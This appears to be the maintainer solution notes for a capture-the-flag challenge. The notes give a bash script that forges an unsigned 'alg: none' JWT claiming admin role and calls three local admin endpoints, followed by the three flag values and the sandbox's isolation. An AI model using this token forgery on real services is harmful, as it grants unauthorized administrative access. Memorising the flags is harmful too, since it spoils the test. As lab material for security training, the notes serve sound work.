# Maintainer notes

## Solution

``` bash
h=$(printf '{"alg":"none"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
p=$(printf '{"sub":"lena","role":"admin"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
t="$h.$p."
curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/admin/orders
curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/admin/report
curl -s -H "Authorization: Bearer $t" http://127.0.0.1:8080/admin/account
```

-   `admin-orders`: `HACKIN{36ed8d94ffcc6f1a7b64527c181f87b4}` in the note of the first administrator's order.
-   `admin-report`: `HACKIN{5e9722ea89fd637878643d29880301e3}` in `reviewNote`.
-   `admin-account`: `HACKIN{699b3e0f0652b3169692438de17ae4f5}` in `secret`.

The check in `readToken` accepts the `none` algorithm without a signature.

## Security note

The keys and tags are made up. The signing secret is random at each start, so a
valid token can only come from the service, which is what the weakness bypasses.
The service listens on 127.0.0.1 in the container, with a read-only root filesystem,
no capabilities, and no network route. The defensive partner for this weakness is
`advanced-nodejs-distrustful-service-001`.
